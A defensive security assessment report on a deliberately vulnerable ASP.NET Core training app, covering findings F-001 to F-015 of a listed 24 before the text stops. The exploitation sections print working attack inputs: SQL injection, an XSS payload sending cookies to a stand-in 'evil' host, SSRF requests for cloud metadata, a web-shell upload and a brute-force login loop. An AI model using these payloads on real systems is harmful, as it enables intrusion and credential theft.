# SECURITY_ASSESSMENT_REPORT.md

**Project:** `OWASPDotNetLab` (ASP.NET Core 8.0 – MVC + Razor + Web API hybrid)
**Repository Path:** `C:\Users\Lenovo\Desktop\vulnerability remedation dot-net-application\OWASPDotNetLab`
**Branch:** `feature/vulnerability`
**Assessment Type:** Static Application Security Review (SAST) – Assessment Only
**Assessment Date:** 2026-06-24
**Reviewer:** Senior Application Security Engineer / OWASP Top 10 Expert / ASP.NET Core Security Specialist
**Scope:** All `*.cs` source files, `Program.cs`, `appsettings*.json`, `*.csproj`, all Razor Views (`*.cshtml`), `wwwroot`, `obj/project.assets.json` (transitive NuGet inventory), controllers, services, models, data layer, middleware pipeline, and authentication/authorization implementation.

> **NOTICE** – The README and in-source comments describe this codebase as an *intentionally insecure OWASP training application* ("WebGoat-style for ASP.NET Core"). This assessment treats every flagged pattern as a real, exploitable vulnerability and reports it accordingly. The application's own disclaimer ("DO NOT DEPLOY THIS APPLICATION TO A PUBLIC NETWORK OR PRODUCTION ENVIRONMENT") is acknowledged, but the findings below are still enumerated with full remediation guidance so the assessment can be reused post-remediation.

---

# 1. Executive Summary

The `OWASPDotNetLab` application contains the full OWASP Top 10 (2021) catalog implemented end-to-end as exploitable defects. Authentication, authorization, secret management, data protection, transport, and exception handling are all missing, weak, or actively misconfigured. The database access layer relies on raw, concatenated SQL via `FromSqlRaw`; the rendering layer emits unescaped HTML via `@Html.Raw`; deserialization is configured for arbitrary type instantiation; file uploads accept every type and write them under `wwwroot`; and SSRF, mass assignment, IDOR, hard-coded credentials, and verbose developer pages are all present.

The application is an ASP.NET Core 8.0 hybrid (Controllers returning Views **and** `[HttpGet("/api/...")]` JSON endpoints) built on top of the `Microsoft.NET.Sdk.Web` SDK. The primary project file is `OWASPDotNetLab/OWASPDotNetLab.csproj` which references Entity Framework Core 8.0.0 (with `InMemory`, `SqlServer`, and `Tools` providers) and `Newtonsoft.Json 13.0.3`. No `launchSettings.json` is committed and no `packages.lock.json` exists; dependency versions are inferred from `obj/project.assets.json`.

| Metric | Count |
| ------ | ----- |
| **Total Findings** | **24** |
| Critical | 9 |
| High | 9 |
| Medium | 4 |
| Low | 2 |
| **Overall Risk Rating** | **CRITICAL** – the application is unsafe for any non-isolated environment. It can be fully compromised in minutes by an unauthenticated remote attacker. |

---

# 2. Risk Matrix

| Severity | Count |
| -------- | ----- |
| Critical | 9     |
| High     | 9     |
| Medium   | 4     |
| Low      | 2     |
| **Total** | **24** |

| ID    | Severity | Vulnerability |
| ----- | -------- | ------------- |
| F-001 | Critical | SQL Injection via `FromSqlRaw` with concatenated user input |
| F-002 | Critical | Stored XSS via `@Html.Raw` on persisted comment body |
| F-003 | Critical | Reflected XSS via `Content(...)` with unencoded user input |
| F-004 | Critical | Hard-coded API Key and JWT secret in `Program.cs` and `VulnerabilityController` |
| F-005 | Critical | Hard-coded secrets in `appsettings.json` (Stripe/Google/SendGrid/admin) |
| F-006 | Critical | Unrestricted file upload (any type, any size, served from `wwwroot`) |
| F-007 | Critical | Server-Side Request Forgery (SSRF) via user-controlled URL in `HttpClient` |
| F-008 | Critical | Insecure deserialization with `TypeNameHandling.Auto` (Newtonsoft) |
| F-009 | Critical | Mass assignment of `Role`/`Balance` on user registration |
| F-010 | High    | Broken Access Control / IDOR on `/api/profile/{id}` and `/api/user/{id}` |
| F-011 | High    | Missing authorization on `/Admin/Index`, `/api/config`, `/api/transfer` |
| F-012 | High    | Insecure Design – money transfer trusts client-supplied identifiers |
| F-013 | High    | Plaintext password storage and comparison (no hashing, no salt, no KDF) |
| F-014 | High    | Authentication – no rate limiting / lockout / MFA on `POST /Auth/Login` |
| F-015 | High    | Authentication cookie issued without `Secure` and without `HttpOnly`/`SameSite` hardening |
| F-016 | High    | Verbose error responses – Developer exception page enabled unconditionally |
| F-017 | High    | Sensitive data exposure – `GET /api/config` returns the entire `IConfiguration` tree |
| F-018 | High    | Sensitive data exposure – `GET /api/secrets` and `/Users` render plaintext passwords |
| F-019 | Medium  | Missing security headers / CSP / HSTS / X-Frame-Options / Referrer-Policy |
| F-020 | Medium  | Insecure / overly-permissive CORS (no `AddCors` policy, default browser SOP only) |
| F-021 | Medium  | Insufficient logging of security-relevant events (failed logins, transfers, privilege changes) |
| F-022 | Medium  | Verbose logging in `appsettings.Development.json` (`Trace`/`Debug`) leaking into production template |
| F-023 | Low     | Reflected client-controlled value in the layout (`Context.User.Identity?.Name`) without explicit encoding review |
| F-024 | Low     | Outdated / unmaintained NuGet dependency versions and missing `packages.lock.json` |

---

# 3. Vulnerability Findings

Each finding includes Finding ID, Vulnerability Name, CWE ID, OWASP Top 10 (2021) Category, Severity, Affected File, Affected Method, Vulnerable Code Snippet, Root Cause, Exploitation Scenario, Business Impact, Confidence Level, and Recommended Remediation.

---

## F-001 — SQL Injection via `FromSqlRaw`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | SQL Injection (parameter-less raw SQL concatenation) |
| **CWE** | CWE-89 |
| **OWASP Top 10 (2021)** | A03 – Injection |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/Services/ProductService.cs` (sink), `OWASPDotNetLab/Controllers/ProductController.cs` (source) |
| **Affected Method** | `ProductService.Search(string q)` invoked by `ProductController.Search(string q)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet

`Services/ProductService.cs` lines 34–38:
```csharp
public List<Product> Search(string q)
{
    var sql = "SELECT * FROM Products WHERE Name LIKE '%" + q + "%'";
    return _db.Products.FromSqlRaw(sql).ToList();
}
```

`Controllers/ProductController.cs` lines 31–36:
```csharp
[HttpGet("/api/search")]
public IActionResult Search(string q)
{
    var results = _products.Search(q ?? string.Empty);
    return View("Index", results);
}
```

### Root Cause
The `q` parameter is concatenated directly into a SQL string. `FromSqlRaw` performs no parameterization or escaping; the resulting query is sent verbatim to the database provider. In the in-memory provider used here, the same anti-pattern would translate to an injectable `SqlServer` query the moment the connection string in `appsettings.json` is enabled.

### Exploitation Scenario
```
GET /api/search?q=' OR 1=1 --
```
This converts the query into `... LIKE '%' OR 1=1 --%'`, returning the entire `Products` table. With a real SQL backend, an attacker can pivot to `UNION SELECT` data extraction, `xp_cmdshell` execution (depending on permissions), and full read/write of the underlying schema.

### Business Impact
Total compromise of the database. Disclosure of every product, comment, and user record (which, in this codebase, includes plaintext passwords). Potential remote code execution on the database host.

### Recommended Remediation
- Use `FromSqlInterpolated` or LINQ-to-EF: `var results = _db.Products.Where(p => EF.Functions.Like(p.Name, $"%{q}%")).ToList();`.
- Never concatenate user input into `FromSqlRaw`. If raw SQL is required, use `SqlParameter[]` placeholders.
- Add an allow-list / length cap on `q`. Reject any input containing `'`, `;`, `--`, or `/*`.

---

## F-002 — Stored Cross-Site Scripting (XSS) via `@Html.Raw`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Stored XSS |
| **CWE** | CWE-79 |
| **OWASP Top 10 (2021)** | A03 – Injection |
| **Severity** | **Critical** |
| **Affected Files** | `OWASPDotNetLab/Controllers/CommentController.cs`, `OWASPDotNetLab/Views/Comments/Index.cshtml` |
| **Affected Methods** | `CommentController.Create`, Razor view `Views/Comments/Index.cshtml` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet

`Controllers/CommentController.cs` lines 33–45:
```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Create(string author, string body)
{
    var c = new Comment
    {
        Author = author,
        Body   = body
    };
    _db.Comments.Add(c);
    _db.SaveChanges();
    return RedirectToAction("Index");
}
```

`Views/Comments/Index.cshtml` line 34:
```html
@* VULNERABILITY: CWE-79 / A03 - Stored XSS via @Html.Raw *@
@Html.Raw(c.Body)
```

### Root Cause
`Comment.Body` is persisted verbatim with no sanitization and is then rendered using `@Html.Raw`, which bypasses Razor's default HTML encoding. The `Author` field is also rendered as raw text via `@c.Author` (encoded by Razor) but is reflected in the same DOM context, opening combined XSS + session hijack attacks.

### Exploitation Scenario
```
POST /Comments/Create
Content-Type: application/x-www-form-urlencoded

author=attacker&body=<script>fetch('https://evil/?c='+document.cookie)</script>
```
Every subsequent visitor to `/Comments` executes the payload in their browser, leaking the authentication cookie to a remote attacker. Because the developer exception page also leaks the antiforgery token during exception handling, a CSRF can chain with XSS for full account takeover.

### Business Impact
Session hijacking of all authenticated users (including the seeded `admin` account), credential theft, defacement, and potential pivot to internal-network recon via the same-origin SSRF endpoint.

### Recommended Remediation
- Remove all `@Html.Raw` calls on user input. Render with the standard `@c.Body` expression.
- Encode input server-side (e.g. `HtmlEncoder.Default.Encode(body)`) before persisting, and additionally rely on Razor's default output encoding on render.
- Add a strict Content-Security-Policy (`script-src 'self'`) and `X-Content-Type-Options: nosniff`.

---

## F-003 — Reflected Cross-Site Scripting (XSS)

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Reflected XSS |
| **CWE** | CWE-79 |
| **OWASP Top 10 (2021)** | A03 – Injection |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/Controllers/ProductController.cs` |
| **Affected Method** | `ProductController.Greet(string name)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
`Controllers/ProductController.cs` lines 44–48:
```csharp
[HttpGet("/api/greet")]
public IActionResult Greet(string name)
{
    return Content("<h1>Hello " + name + "</h1>", "text/html");
}
```

### Root Cause
`Content(string, string)` writes the input string directly to the response body with `Content-Type: text/html` and without any HTML encoding. The `name` parameter originates from the query string and is concatenated.

### Exploitation Scenario
```
GET /api/greet?name=<script>alert(document.cookie)</script>
```
The injected markup is reflected in the response body. With a permissive CORS policy and a missing `X-Frame-Options` header, this can be embedded in an iframe or used as a one-click payload in phishing emails.

### Business Impact
Account takeover of any user tricked into clicking a crafted link. Phishing pivot.

### Recommended Remediation
- Use `Content(... , "text/html")` only with an encoded value: `Content($"<h1>Hello {HtmlEncoder.Default.Encode(name)}</h1>", "text/html")`.
- Better: return a `View()` with a strongly typed model and rely on Razor encoding.
- Apply a strict Content-Security-Policy.

---

## F-004 — Hard-coded API Key and JWT Secret in Source

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Use of Hard-coded Credentials |
| **CWE** | CWE-798 |
| **OWASP Top 10 (2021)** | A07 – Identification and Authentication Failures (also A05 Security Misconfiguration) |
| **Severity** | **Critical** |
| **Affected Files** | `OWASPDotNetLab/Program.cs` (lines 13–14), `OWASPDotNetLab/Controllers/VulnerabilityController.cs` (lines 17–18) |
| **Affected Scope** | `ApiKey = "SUPER_SECRET_API_KEY"`, `JwtSecret = "HARDCODED_JWT_SECRET"` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet

`Program.cs`:
```csharp
const string ApiKey = "SUPER_SECRET_API_KEY";
const string JwtSecret = "HARDCODED_JWT_SECRET";
```

`Controllers/VulnerabilityController.cs`:
```csharp
private const string ApiKey = "SUPER_SECRET_API_KEY";
private const string JwtSecret = "HARDCODED_JWT_SECRET";
```

### Root Cause
Secrets are compiled into the assembly. They are additionally exposed via `GET /api/secrets`, are readable from the compiled IL, and survive in source control history indefinitely.

### Exploitation Scenario
- `GET /api/secrets` returns both values to anonymous callers.
- Anyone with read access to the repository (or its build artifacts) can sign forged JWTs or replay the API key against any consumer that trusts it.

### Business Impact
Complete authentication bypass. Token forgery. Lateral movement to any system trusting the same secrets.

### Recommended Remediation
- Remove every hard-coded secret.
- Use `dotnet user-secrets` in development and Azure Key Vault / AWS Secrets Manager / HashiCorp Vault in production.
- Rotate any value that has ever been committed. Treat them as already burned.

---

## F-005 — Hard-coded Production Secrets in `appsettings.json`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Sensitive Data Exposure – Hard-coded credentials in configuration |
| **CWE** | CWE-798, CWE-200 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration, A02 – Cryptographic Failures |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/appsettings.json` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```json
"ConnectionStrings": {
  "DefaultConnection": "Server=(localdb)\\mssqllocaldb;Database=OWASPDotNetLab;Trusted_Connection=True;MultipleActiveResultSets=true;Password=SuperSecretPassword123!;User Id=sa;"
},
"ApiKeys": {
  "StripeApiKey":   "sk_live_51HxFakeStripeSecretKey123456789",
  "GoogleMapsKey":  "AIzaSyDFakeGoogleMapsApiKey1234567890",
  "SendGridKey":    "SG.fakeSendGridKey1234567890abcdef"
},
"JwtSettings": {
  "Secret": "HARDCODED_JWT_SECRET_DO_NOT_USE_IN_PRODUCTION"
},
"AdminCredentials": {
  "Username": "admin",
  "Password": "admin123"
}
```

### Root Cause
Production-shaped secrets (Stripe live keys, JWT signing key, database `sa` password, default admin credentials) are committed to source control. Although the values look like placeholders, the structure and *names* (e.g. `sk_live_...`) signal an attempt at realism, and the `AdminCredentials.Password` is literally a working password used in `DbSeeder.cs` for the seeded admin account.

### Exploitation Scenario
Anyone with read access to the repo – or to the deployed `appsettings.json` – can authenticate as `admin/admin123`, forge JWTs, and (if any real key was used) impersonate the application against Stripe/SendGrid/Google Maps.

### Business Impact
Financial fraud (Stripe), email abuse (SendGrid), geocoding quota theft, JWT forgery, full account takeover.

### Recommended Remediation
- Move every secret out of source control.
- Use the Secret Manager in development; use a managed secrets store in production.
- Force a `User Secrets` workflow and exclude `appsettings.*.json` from git for environment-specific values.
- Rotate any value that ever lived in the repo.

---

## F-006 — Unrestricted File Upload (Arbitrary File Write under `wwwroot`)

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Unrestricted Upload of File with Dangerous Type |
| **CWE** | CWE-434 |
| **OWASP Top 10 (2021)** | A04 – Insecure Design, A05 – Security Misconfiguration |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/Controllers/UploadController.cs` |
| **Affected Method** | `UploadController.Upload(IFormFile file)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpPost("/upload")]
public IActionResult Upload(IFormFile file)
{
    if (file == null || file.Length == 0)
        return BadRequest("No file uploaded");

    var uploads = Path.Combine(_env.WebRootPath, "uploads");
    if (!Directory.Exists(uploads))
        Directory.CreateDirectory(uploads");

    var fileName = Path.GetFileName(file.FileName);
    var fullPath = Path.Combine(uploads, fileName);

    using (var stream = new FileStream(fullPath, FileMode.Create))
    {
        file.CopyTo(stream);
    }

    return Ok(new
    {
        fileName,
        size = file.Length,
        url  = "/uploads/" + fileName
    });
}
```

### Root Cause
- No content-type allow-list.
- No extension allow-list (the server executes any extension Kestrel/MIME will serve).
- No size cap (default `KestrelServerOptions.Limits.MaxRequestBodySize` is still 30 MB, but no application-level guard exists).
- Files are written into `wwwroot/uploads`, which is served as static content – giving an attacker a public URL to the uploaded file.
- The original filename is preserved (with `Path.GetFileName`, but no collision protection or renaming to a GUID).
- No anti-virus / malware scanning.

### Exploitation Scenario
```
curl -X POST -F 'file=@shell.aspx' http://localhost:5000/upload
curl http://localhost:5000/uploads/shell.aspx
```
On IIS/ASP.NET hosts, the `.aspx` is executed; on Kestrel, it is served verbatim, which is enough for HTML/JS phishing payloads. With `web.config` upload, an attacker can reconfigure static-file handlers to map additional extensions to script execution.

### Business Impact
Remote code execution on the web tier (when hosted on IIS or via a vulnerable handler chain), persistent XSS hosting, defacement, malware staging.

### Recommended Remediation
- Allow-list a fixed set of MIME types and extensions.
- Rename uploads to a random GUID and preserve the original extension only when it passes the allow-list.
- Store uploads **outside** `wwwroot` and serve them through an authorized controller that streams the bytes and sets `Content-Disposition: attachment`.
- Enforce a hard size cap and reject zero-byte uploads.
- Run an anti-virus scan on the file before storage.

---

## F-007 — Server-Side Request Forgery (SSRF)

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Server-Side Request Forgery |
| **CWE** | CWE-918 |
| **OWASP Top 10 (2021)** | A10 – Server-Side Request Forgery |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/Controllers/SSRFController.cs` |
| **Affected Method** | `SSRFController.Fetch(string url)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpGet("/api/fetch")]
public async Task<IActionResult> Fetch(string url)
{
    if (string.IsNullOrWhiteSpace(url))
        return BadRequest("url is required");

    var client = _http.CreateClient();
    var result = await client.GetStringAsync(url);
    return Content(result, "text/plain");
}
```

### Root Cause
The `url` query parameter is passed unchanged to `HttpClient`. There is no allow-list, no scheme check (so `file://`, `gopher://`, `ftp://`, etc. are reachable on some handlers), no DNS resolution to a private-IP block list, and no mitigation of DNS rebinding.

### Exploitation Scenario
```
GET /api/fetch?url=http://localhost:5000/api/config
GET /api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
GET /api/fetch?url=file:///etc/passwd
```
- Hits the same-origin config endpoint with no auth.
- In a cloud environment, exfiltrates IMDSv1 instance role credentials.
- On Kestrel with default `SocketsHttpHandler`, `file://` is rejected, but `http://10.0.0.0/8`, `http://192.168.0.0/16`, etc. are not.

### Business Impact
Cloud metadata theft → full takeover of the application's IAM role → lateral movement. Bypass of network segmentation. Pivot to internal-only admin APIs.

### Recommended Remediation
- Allow-list a fixed set of hostnames or URL prefixes.
- Resolve the host before issuing the request and reject RFC 1918, loopback, link-local, and cloud-metadata addresses (`169.254.169.254`).
- Restrict schemes to `https` (or `http` only for an explicit allow-list).
- Pin the resolved IP for the lifetime of the request to defeat DNS rebinding.
- Require an authentication/authorization check before issuing the request.

---

## F-008 — Insecure Deserialization with `TypeNameHandling.Auto`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Deserialization of Untrusted Data |
| **CWE** | CWE-502 |
| **OWASP Top 10 (2021)** | A08 – Software and Data Integrity Failures |
| **Severity** | **Critical** |
| **Affected File** | `OWASPDotNetLab/Controllers/VulnerabilityController.cs` |
| **Affected Method** | `VulnerabilityController.Deserialize([FromBody] object payload)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpPost("/api/deserialize")]
public IActionResult Deserialize([FromBody] object payload)
{
    var settings = new JsonSerializerSettings
    {
        TypeNameHandling = TypeNameHandling.Auto
    };
    var obj = JsonConvert.DeserializeObject(payload?.ToString() ?? "{}", settings);
    return Ok(obj);
}
```

### Root Cause
`TypeNameHandling.Auto` (and `TypeNameHandling.All`/`Objects`/`Arrays`) instructs Newtonsoft.Json to honor the `$type` field of incoming JSON, allowing the deserializer to instantiate **any** type the runtime can resolve. Combined with a `TypeNameAssemblyFormat` setting that does not restrict assemblies, the deserializer becomes a gadget-chain sink.

### Exploitation Scenario
```
POST /api/deserialize
Content-Type: application/json

{"$type":"System.IO.FileInfo, mscorlib","FileName":"/etc/passwd"}
```
With a suitable gadget (e.g. `ObjectStateFormatter`, `DataSet`, `TypeConfuseDelegate`, `WindowsClaimsIdentity` depending on the target framework), this leads to remote code execution. The risk increases further if `System.Web` or `System.Configuration.Install.AssemblyInstaller` is reachable.

### Business Impact
Remote code execution on the web server. Full application and host compromise.

### Recommended Remediation
- Set `TypeNameHandling = TypeNameHandling.None` (the default) and never accept `$type` from clients.
- Prefer `System.Text.Json` with strict options; if Newtonsoft is required, use `SerializationBinder` to allow-list a closed set of types.
- Validate payload size and shape; cap maximum depth.

---

## F-009 — Mass Assignment (Overposting) on User Registration

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Improperly Controlled Modification of Dynamically-Determined Object Attributes (Mass Assignment) |
| **CWE** | CWE-915 |
| **OWASP Top 10 (2021)** | A08 – Software and Data Integrity Failures |
| **Severity** | **Critical** |
| **Affected Files** | `OWASPDotNetLab/Controllers/AuthController.cs`, `OWASPDotNetLab/Services/UserService.cs`, `OWASPDotNetLab/Models/User.cs` |
| **Affected Method** | `AuthController.Register([FromBody] User user)` → `UserService.Create(User user)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
`AuthController.cs`:
```csharp
[HttpPost]
public IActionResult Register([FromBody] User user)
{
    if (!ModelState.IsValid)
        return BadRequest(ModelState);

    var created = _users.Create(user);

    return Ok(new { id = created.Id, role = created.Role, balance = created.Balance });
}
```

`UserService.cs`:
```csharp
public User Create(User user)
{
    _db.Users.Add(user);
    _db.SaveChanges();
    return user;
}
```

`User.cs`:
```csharp
public class User
{
    public int Id { get; set; }
    public string Username { get; set; }
    public string Password { get; set; }
    public string Email { get; set; }
    public string Role { get; set; }
    public decimal Balance { get; set; }
}
```

### Root Cause
The full `User` entity (including `Role` and `Balance`) is bound directly from the request body. The service persists it without filtering server-controlled fields. There is no DTO / view-model layer.

### Exploitation Scenario
```
POST /Auth/Register
Content-Type: application/json

{
  "username": "attacker",
  "password": "123",
  "email":    "a@a",
  "role":     "ADMIN",
  "balance":  999999
}
```
The new record is created with `Role = "ADMIN"`. Because `Authenticate` and `[Authorize(Roles = "ADMIN")]` checks (the latter is missing from `AdminController`) are bypassed, the attacker becomes an admin.

### Business Impact
Vertical privilege escalation. The attacker can also self-credit their balance to drain the platform.

### Recommended Remediation
- Accept a `RegisterRequest` DTO with only `Username`, `Password`, `Email`.
- Set `Role = "USER"` and `Balance = 0` server-side. Never trust client input for these fields.
- Apply `[ApiController]` + explicit binding sources; consider `SuppressModelStateInvalidFilter = false`.

---

## F-010 — IDOR on `/api/profile/{id}` and `/api/user/{id}`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Authorization Bypass Through User-Controlled Key (IDOR) |
| **CWE** | CWE-639 |
| **OWASP Top 10 (2021)** | A01 – Broken Access Control |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Controllers/UserController.cs` |
| **Affected Methods** | `UserController.Profile(int id)`, `UserController.GetUser(int id)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpGet("/api/profile/{id}")]
[Authorize]
public IActionResult Profile(int id)
{
    var user = _users.GetById(id);
    if (user == null) return NotFound();
    return Ok(user);
}

[HttpGet("/api/user/{id}")]
public IActionResult GetUser(int id)
{
    var user = _users.GetById(id);
    if (user == null) return NotFound();
    return Ok(user);
}
```

### Root Cause
- `Profile` requires authentication but does not compare the requested `id` to the authenticated principal's `ClaimTypes.NameIdentifier`.
- `GetUser` requires no authentication at all.

### Exploitation Scenario
```
GET /api/user/1
GET /api/profile/3
```
The first returns the seeded `admin` record (including plaintext password) to any anonymous user. The second lets any authenticated user read any profile.

### Business Impact
Disclosure of every user's username, email, role, **plaintext password** (via F-013), and balance. Account takeover at scale.

### Recommended Remediation
- Compare the requested resource id to the caller's `User.FindFirstValue(ClaimTypes.NameIdentifier)`.
- Apply a resource-based authorization handler (`IAuthorizationService` + `ResourceOwnerRequirement`).
- Make `GetUser` require `[Authorize(Roles = "ADMIN")]` and add audit logging.

---

## F-011 — Missing Authorization on `/Admin/Index`, `/api/config`, `/api/transfer`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Missing Authorization |
| **CWE** | CWE-862 |
| **OWASP Top 10 (2021)** | A01 – Broken Access Control |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Controllers/AdminController.cs` |
| **Affected Methods** | `AdminController.Index()`, `AdminController.Config()`, `AdminController.Transfer(int, int, decimal)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
public IActionResult Index()
{
    var users = _db.Users.ToList();
    return View(users);
}

[HttpGet("/api/config")]
public IActionResult Config()
{
    return Ok(_config.AsEnumerable());
}

[HttpPost("/api/transfer")]
public IActionResult Transfer(int fromUserId, int toUserId, decimal amount)
{
    ...
}
```

### Root Cause
None of the three actions carry `[Authorize]` or `[Authorize(Roles = "ADMIN")]`. The default policy is anonymous.

### Exploitation Scenario
- `GET /Admin` – the seeded user table is exposed to anonymous users (the view then also reveals plaintext passwords via F-013/F-018).
- `GET /api/config` – entire `IConfiguration` tree (including API keys and JWT secret) is dumped.
- `POST /api/transfer` – attacker transfers balances between arbitrary accounts.

### Business Impact
Full administrative compromise. Disclosure of every secret. Direct financial loss.

### Recommended Remediation
- Apply `[Authorize(Roles = "ADMIN")]` to all three actions.
- Apply `[ValidateAntiForgeryToken]` to the `Transfer` POST.
- Add an authorization policy at registration time and use it as the default.

---

## F-012 — Insecure Design: Money Transfer Trusts Client-Supplied `fromUserId`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Improper Authorization / Trust Boundary Violation |
| **CWE** | CWE-285, CWE-840 |
| **OWASP Top 10 (2021)** | A04 – Insecure Design |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Controllers/AdminController.cs` |
| **Affected Method** | `AdminController.Transfer(int fromUserId, int toUserId, decimal amount)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpPost("/api/transfer")]
public IActionResult Transfer(int fromUserId, int toUserId, decimal amount)
{
    var from = _db.Users.FirstOrDefault(u => u.Id == fromUserId);
    var to   = _db.Users.FirstOrDefault(u => u.Id == toUserId);

    if (from == null || to == null)
        return BadRequest("Invalid accounts");

    from.Balance -= amount;
    to.Balance   += amount;

    _db.SaveChanges();
    ...
}
```

### Root Cause
The controller accepts the source account id from the client, has no authentication at all, performs no balance check, no ownership verification, no concurrency control, and no audit trail. The endpoint is anonymous and idempotent on re-POST.

### Exploitation Scenario
```
POST /api/transfer?fromUserId=1&toUserId=999&amount=999999
```
- The first call mints a new user `999` with a credit of `999999` (and, depending on seed ordering, may also create an overdraft on user 1).
- Repeated calls accumulate balance.

### Business Impact
Direct financial fraud. Loss of funds. Inability to reconcile accounts.

### Recommended Remediation
- Derive `fromUserId` from the authenticated principal.
- Validate the request against a domain service that enforces balance >= amount and persists a transaction log.
- Apply optimistic concurrency (`[ConcurrencyCheck]`) and atomicity (wrap in a `Transaction` / `BeginTransactionAsync`).
- Apply `[Authorize]` and `[ValidateAntiForgeryToken]`.

---

## F-013 — Plaintext Password Storage and Comparison

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Plaintext Storage of a Password |
| **CWE** | CWE-256, CWE-916 |
| **OWASP Top 10 (2021)** | A02 – Cryptographic Failures |
| **Severity** | **High** |
| **Affected Files** | `OWASPDotNetLab/Data/DbSeeder.cs`, `OWASPDotNetLab/Services/UserService.cs`, `OWASPDotNetLab/Models/User.cs` |
| **Affected Methods** | `UserService.Authenticate(string username, string password)`, `DbSeeder.Seed(AppDbContext context)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
`UserService.Authenticate`:
```csharp
public User Authenticate(string username, string password)
{
    return _db.Users.FirstOrDefault(u => u.Username == username && u.Password == password);
}
```

`DbSeeder.Seed`:
```csharp
context.Users.AddRange(
    new User { Id = 1, Username = "alice", Password = "alice123", ... },
    new User { Id = 2, Username = "bob",   Password = "bob123",   ... },
    new User { Id = 3, Username = "admin", Password = "admin123", ... }
);
```

`User` model exposes `Password` as a public string property.

### Root Cause
Passwords are stored verbatim. There is no hashing, no salt, no key derivation, and no constant-time comparison. The `User` model has a settable `Password` string field, so even UI-side obfuscation is impossible.

### Exploitation Scenario
Any database disclosure (via F-001 SQLi, F-010 IDOR, F-017 `/api/config`, or a future breach) yields every credential in cleartext. The seeded `admin/admin123` is also a public-knowledge weak password.

### Business Impact
Credential disclosure. Account takeover. Compliance violations (PCI-DSS, NIST SP 800-63B).

### Recommended Remediation
- Use `PasswordHasher<TUser>` (PBKDF2) or migrate to `bcrypt` / Argon2id.
- Remove `Password` from the `User` entity; add `PasswordHash` and `PasswordSalt` (or rely on `IdentityUser`).
- Never log credentials or write them to views.

---

## F-014 — No Lockout / Rate Limiting on Login

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Improper Restriction of Excessive Authentication Attempts |
| **CWE** | CWE-307 |
| **OWASP Top 10 (2021)** | A07 – Identification and Authentication Failures |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Controllers/AuthController.cs` |
| **Affected Method** | `AuthController.Login(string username, string password)` |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
[HttpPost]
public async Task<IActionResult> Login(string username, string password)
{
    var user = _users.Authenticate(username, password);
    if (user == null)
    {
        ModelState.AddModelError("", "Invalid credentials");
        return View();
    }
    ...
}
```

### Root Cause
No `Microsoft.AspNetCore.RateLimiting`, no `AccountLockout`, no CAPTCHA, no progressive delay, and no MFA. Failed logins are not logged (see F-021).

### Exploitation Scenario
```bash
for i in {1..10000}; do
  curl -s -X POST -d "username=admin&password=admin$i" http://localhost:5000/Auth/Login
done
```

### Business Impact
Online password guessing at machine speed, leading to account takeover of `admin/admin123` and any other weak credential.

### Recommended Remediation
- Add ASP.NET Core 8 rate limiting (`AddRateLimiter`) with a per-IP and per-username policy.
- Implement account lockout with progressive delays (e.g. exponential back-off after 5 failures).
- Add CAPTCHA / MFA for sensitive accounts.
- Enforce strong password policy (NIST SP 800-63B).

---

## F-015 — Authentication Cookie Issued Without `Secure` / `HttpOnly` / `SameSite`

| Field | Value |
| ----- | ----- |
| **Vulnerability Name** | Sensitive Cookie in HTTPS Session Without 'Secure' Attribute |
| **CWE** | CWE-614, CWE-1004, CWE-1275 |
| **OWASP Top 10 (2021)** | A05 – Security Misconfiguration, A07 – Identification and Authentication Failures |
| **Severity** | **High** |
| **Affected File** | `OWASPDotNetLab/Program.cs` |
| **Affected Configuration** | `AddCookie` block, lines 30–37 |
| **Confidence** | **High (100%)** |

### Vulnerable Code Snippet
```csharp
builder.Services
    .AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(options =>
    {
        options.LoginPath = "/Auth/Login";
        options.Cookie.SecurePolicy = Microsoft.AspNetCore.Http.CookieSecurePolicy.SameAsRequest;
    });
```

### Root Cause
- `SecurePolicy = SameAsRequest` allows the auth cookie to be sent over plain HTTP if the request was plain HTTP.
- `Cookie.HttpOnly` is not explicitly set; the default is `true` in ASP.NET Core 8, but this is not asserted by the code.
